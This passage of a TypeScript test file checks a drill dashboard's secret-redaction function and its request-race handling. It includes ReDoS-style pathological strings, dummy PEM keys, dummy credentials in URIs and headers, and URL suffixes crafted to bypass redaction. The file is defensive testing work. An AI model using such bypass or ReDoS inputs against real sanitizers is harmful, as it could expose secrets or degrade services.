      `https://hooks.slack.com/services/${"a".repeat(24_000)}${".".repeat(12_000)}`,
      `https://hooks.slack.com/services/${"]".repeat(24_000)}`,
      `${" ".repeat(24_000)}tail${" ".repeat(24_000)}`,
    ];

    for (const sample of pathologicalInputs) {
      errPayload = sample;
      const t0 = performance.now();
      await harness.drillUi.runDrill();
      const elapsedMs = performance.now() - t0;
      expect(elapsedMs, `ReDoS check exceeded 100ms (${elapsedMs.toFixed(1)}ms)`).toBeLessThan(100);
    }

    // Normal redaction & idempotency still work cleanly
    errPayload = "Alert ops.team+drill@sub.example.com at https://hooks.slack.com/services/a/b/c.";
    await harness.drillUi.runDrill();
    const expectedRedacted = "Alert [redacted-email] at https://hooks.slack.com/[REDACTED_PATH].";
    expect(harness.getEl("drill-action-out").textContent).toBe(expectedRedacted);
    expect(harness.drillUi.scrubText(expectedRedacted)).toBe(expectedRedacted);

    // PEM block redaction
    const pemSample = [
      "Prefix ",
      "-----",
      "BEGIN PRIVATE KEY",
      "-----\nABCDEF123456\n",
      "-----",
      "END PRIVATE KEY",
      "----- suffix",
    ].join("");
    expect(harness.drillUi.scrubText(pemSample)).toBe("Prefix [REDACTED] suffix");
  });

  it("guards stale drill & scenario responses with AbortController + sequence numbers, handles 401/fallback, and resets cleanly on clearDrillView()", async () => {
    const hardenedReport = runResilienceDrill({
      accounts: makeHardenedPool(),
      request: { scenario: "all" },
      nowMs: NOW_MS,
      homeDir: FAKE_HOME,
    });
    const fragileReport = runResilienceDrill({
      accounts: makeFragilePool(),
      request: { scenario: "provider_outage" },
      nowMs: NOW_MS,
      homeDir: FAKE_HOME,
    });

    const heldRuns: Array<{ signal?: AbortSignal; resolve: (v: unknown) => void }> = [];
    const heldScenarios: Array<{ signal?: AbortSignal; resolve: (v: unknown) => void }> = [];
    let holdRun = true;
    let holdScenario = true;
    let scenarioStatus = 200;
    let runStatus = 200;

    const harness = createDrillVm(
      async (input, init) => {
        const url = String(input);
        if (url === "/api/drill/scenarios") {
          if (scenarioStatus !== 200) {
            return okJson({ error: "Scenario service unavailable" }, scenarioStatus);
          }
          if (holdScenario) {
            return new Promise((resolve) => {
              heldScenarios.push({ signal: init?.signal ?? undefined, resolve });
            });
          }
          return okJson({
            schemaVersion: 1,
            scenarios: [
              { id: "all", name: "Full Suite", description: "Custom all desc", builtin: false },
              {
                id: "provider_outage",
                name: "Provider Outage",
                description: "Custom outage desc",
                builtin: true,
              },
            ],
            builtinCount: 1,
            totalCount: 2,
          });
        }
        if (url === "/api/drill") {
          if (runStatus !== 200) {
            return okJson({ error: "Unauthorized" }, runStatus);
          }
          if (holdRun) {
            return new Promise((resolve) => {
              heldRuns.push({ signal: init?.signal ?? undefined, resolve });
            });
          }
          return okJson(hardenedReport);
        }
        return okJson({ error: "Not found" }, 404);
      },
      { useFetchJsonSafe: false },
    );

    // 1. Overlapping runDrill(): second call aborts first, late first response CANNOT clobber second
    const slowRun1 = harness.drillUi.runDrill({ scenario: "provider_outage" });
    expect(heldRuns).toHaveLength(1);
    expect(heldRuns[0]?.signal?.aborted).toBe(false);
    expect(harness.getEl("drill-run-btn").disabled).toBe(true);

    holdRun = false;
    const fastRun2 = await harness.drillUi.runDrill({ scenario: "all" });
    expect(fastRun2?.overallScore).toBe(hardenedReport.overallScore);
    expect(heldRuns[0]?.signal?.aborted).toBe(true);
    expect(harness.getEl("drill-run-btn").disabled).toBe(false);

    // Resolve stale first run with fragileReport -> MUST be ignored
    heldRuns[0]?.resolve(okJson(fragileReport));
    expect(await slowRun1).toBeNull();
    expect(harness.getEl("drill-status-badge").textContent).toContain(
      `${hardenedReport.overallScore}/100`,
    );
    expect(collectText(harness.getEl("drill-summary-wrap"))).toContain(
      `${hardenedReport.overallScore} / 100`,
    );

    // 2. clearDrillView() aborts in-flight scenario & drill requests, resets form & DOM, ignores late responses
    holdRun = true;
    holdScenario = true;
    harness.getEl("drill-target-provider").value = "openai";
    harness.getEl("drill-target-account").value = "codex-primary";
    harness.getEl("drill-profile").value = "regulated-zdr";
    harness.getEl("drill-respect-plan-limits").checked = false;

    const heldScReq = harness.drillUi.loadDrillScenarios();
    const heldRunReq = harness.drillUi.runDrill();
    const lastSc = heldScenarios[heldScenarios.length - 1];
    const lastRun = heldRuns[heldRuns.length - 1];
    expect(lastSc?.signal?.aborted).toBe(false);
    expect(lastRun?.signal?.aborted).toBe(false);

    harness.drillUi.clearDrillView();

    expect(lastSc?.signal?.aborted).toBe(true);
    expect(lastRun?.signal?.aborted).toBe(true);
    expect(harness.getEl("drill-status-badge").textContent).toBe("locked");
    expect(harness.getEl("drill-summary-wrap").children).toHaveLength(0);
    expect(harness.getEl("drill-scenarios-wrap").children).toHaveLength(0);
    expect(harness.getEl("drill-matrix-wrap").children).toHaveLength(0);
    expect(harness.getEl("drill-insights-grid").children).toHaveLength(0);
    expect(harness.getEl("drill-action-out").style.display).toBe("none");
    expect(harness.getEl("drill-target-provider").value).toBe("");
    expect(harness.getEl("drill-target-account").value).toBe("");
    expect(harness.getEl("drill-profile").value).toBe("");
    expect(harness.getEl("drill-respect-plan-limits").checked).toBe(true);
    expect(harness.getEl("drill-run-btn").disabled).toBe(false);

    // Late resolutions after clearDrillView() MUST NOT repopulate DOM
    lastSc?.resolve(okJson({ schemaVersion: 1, scenarios: [] }));
    lastRun?.resolve(okJson(hardenedReport));
    expect(await heldScReq).toBeNull();
    expect(await heldRunReq).toBeNull();
    expect(harness.getEl("drill-summary-wrap").children).toHaveLength(0);
    expect(harness.getEl("drill-status-badge").textContent).toBe("locked");

    // syncAdminState() restores locked -> ready without disabling buttons
    harness.drillUi.syncAdminState();
    expect(harness.getEl("drill-status-badge").textContent).toBe("ready");
    expect(harness.getEl("drill-run-btn").disabled).toBe(false);

    // 3. GET /api/drill/scenarios 503 fallback preserves canonical catalog
    scenarioStatus = 503;
    const fallback = await harness.drillUi.loadDrillScenarios();
    expect(Array.isArray(fallback)).toBe(true);
    expect((fallback as unknown[]).length).toBe(DRILL_SCENARIO_IDS.length);
    expect(harness.getEl("drill-action-out").textContent).toContain("built-in drill scenario");

    // 4. Outer sessionSeq bump invalidates in-flight run without AbortController
    const noAbortHeld: Array<(v: unknown) => void> = [];
    const noAbortHarness = createDrillVm(
      async (input) => {
        if (String(input) === "/api/drill") {
          return new Promise((resolve) => {
            noAbortHeld.push(resolve);
          });
        }
        return okJson({}, 404);
      },
      { omitAbortController: true },
    );
    const raceRun = noAbortHarness.drillUi.runDrill();
    noAbortHarness.bumpSessionSeq();
    noAbortHeld[0]?.(okJson(hardenedReport));
    expect(await raceRun).toBeNull();
    expect(noAbortHarness.getEl("drill-summary-wrap").children).toHaveLength(0);

    // 5. HTTP 401 triggers handleAuthExpired + clearDrillView()
    scenarioStatus = 200;
    runStatus = 401;
    expect(await harness.drillUi.runDrill()).toBeNull();
    expect(harness.authExpiredCalls).toHaveLength(1);
    expect(harness.getEl("drill-status-badge").textContent).toBe("locked");
  });

  it("redacts truncated unclosed PEM key bodies and handles repeated BEGIN headers in linear O(N) time", async () => {
    const pemHeader = `${"-----"}BEGIN RSA PRIVATE KEY${"-----"}`;
    const bodyFrag = ["MIIEvQIBADAN", "BgkqhkiG9w0B", "AQEFAASCBKcw"].join("");
    const truncatedPem = `Leak: ${pemHeader}\n${bodyFrag}`;
    const adversarialRepeat = pemHeader.repeat(5000);
    const pemReport = {
      ...runResilienceDrill({
        accounts: makeHardenedPool(),
        request: { scenario: "all" },
        nowMs: NOW_MS,
        homeDir: FAKE_HOME,
      }),
      advisories: [truncatedPem, adversarialRepeat],
    };
    const vmHarness = createDrillVm(async (input) => {
      if (String(input) === "/api/drill/scenarios") {
        return okJson({ schemaVersion: 1, scenarios: [] });
      }
      return okJson(pemReport);
    });
    const startMs = performance.now();
    await vmHarness.drillUi.runDrill();
    expect(performance.now() - startMs).toBeLessThan(500);
    const rendered = collectText(vmHarness.getEl("drill-insights-grid"));
    expect(rendered).toContain("[REDACTED]");
    expect(rendered).not.toContain(bodyFrag);
  });

  it("blocks /[REDACTED_PATH] URL suffix bypasses, redacts non-HTTP credentialed URIs and ~/... paths, and handles IPv6 URLs cleanly", () => {
    const vmHarness = createDrillVm(async () => okJson({}, 200));
    const scrub = vmHarness.drillUi.scrubText;

    // 1. Suffix bypass attempts ending with /[REDACTED_PATH] MUST still strip userinfo & secret paths.
    const slackBypass =
      "https://hooks.slack.com/services/T123/B456/MySecretWebhookTok/[REDACTED_PATH]";
    expect(scrub(slackBypass)).toBe("https://hooks.slack.com/[REDACTED_PATH]");

    const authLocalBypass = "https://admin:MyPassword123@localhost/internal/[REDACTED_PATH]";
    expect(scrub(authLocalBypass)).toBe("https://localhost/[REDACTED_PATH]");

    const fullBypass =
      "https://alice:supersecret@hooks.slack.com/services/T00/B00/XXXX/[REDACTED_PATH]";
    expect(scrub(fullBypass)).toBe("https://hooks.slack.com/[REDACTED_PATH]");

    // Genuinely masked URL remains idempotent.
    expect(scrub("https://example.com/[REDACTED_PATH]")).toBe(
      "https://example.com/[REDACTED_PATH]",
    );

    // Bare and bracketed IPv6 URLs keep valid host brackets while masking paths.
    expect(scrub("http://[::1]")).toBe("http://[::1]");
    expect(scrub("[http://[::1]:7842/secret?token=abc]")).toBe(
      "[http://[::1]:7842/[REDACTED_PATH]]",
    );

    // 2. Non-HTTP credentialed URIs (postgres, redis, mongodb, mysql, amqp, wss) are redacted.
    expect(scrub("postgres://admin:SuperSecretPass@127.0.0.1:5432/prod")).toBe(
      "postgres://[REDACTED]@127.0.0.1:5432/prod",
    );
    expect(scrub("redis://:RedisPass99@127.0.0.1:6379/0")).toBe(
      "redis://[REDACTED]@127.0.0.1:6379/0",
    );
    expect(scrub("mongodb+srv://dbuser:DbSecret@cluster.internal/app")).toBe(
      "mongodb+srv://[REDACTED]@cluster.internal/app",
    );
    expect(scrub("mysql://root:RootPw123@127.0.0.1:3306/main")).toBe(
      "mysql://[REDACTED]@127.0.0.1:3306/main",
    );
    expect(scrub("amqps://guest:AmqpPw@broker.internal:5671/vhost")).toBe(
      "amqps://[REDACTED]@broker.internal:5671/vhost",
    );
    expect(scrub("wss://streamTok@stream.internal/events")).toBe(
      "wss://[REDACTED]@stream.internal/events",
    );

    // 3. Tilde home paths are redacted.
    const scrubbedTilde = scrub("Failed loading ~/private-folder/secret.env for audit");
    expect(scrubbedTilde).toBe("Failed loading <redacted-path> for audit");
    expect(scrubbedTilde).not.toContain("private-folder");
    expect(scrubbedTilde).not.toContain("secret.env");

    // 4. Backslash stop delimiter in fallback URL authority parser when new URL() throws.
    const malformedBackslash = "http://bad[host\\secret_path\\leak?token=abc123";
    const scrubbedMalformed = scrub(malformedBackslash);
    expect(scrubbedMalformed).toBe("http://bad[host/[REDACTED_PATH]");
    expect(scrubbedMalformed).not.toContain("secret_path");
    expect(scrubbedMalformed).not.toContain("abc123");

    // Comma/semicolon inside URLs stay intact within match while trailing ','/';' are preserved.
    const scrubbedCommaSemi = scrub(
      "See https://api.example.com/a,b;c?x-api-key=secret99, and https://api.example.com/p;x=1;",
    );
    expect(scrubbedCommaSemi).toBe(
      "See https://api.example.com/[REDACTED_PATH], and https://api.example.com/[REDACTED_PATH];",
    );
    expect(scrubbedCommaSemi).not.toContain("secret99");

    // 5. Authorization / Proxy-Authorization Basic, Digest, Token credentials.
    const basicCred = ["dXNl", "cjpw", "YXNz", "MTIz"].join("");
    expect(scrub(`Authorization: Basic ${basicCred}`)).toBe("Authorization: Basic [REDACTED]");
    expect(scrub(`Proxy-Authorization: Basic ${basicCred}`)).toBe(
      "Proxy-Authorization: Basic [REDACTED]",
    );
    expect(scrub("authorization: Digest digestSecret99")).toBe("authorization: Digest [REDACTED]");
    expect(scrub("Authorization: Token myTokenVal99")).toBe("Authorization: Token [REDACTED]");

    const t0 = performance.now();
    scrub(
      `Proxy-Authorization: Basic ${" ".repeat(20_000)} http://bad[host\\${"a".repeat(20_000)}`,
    );
    expect(performance.now() - t0).toBeLessThan(100);
  });
});
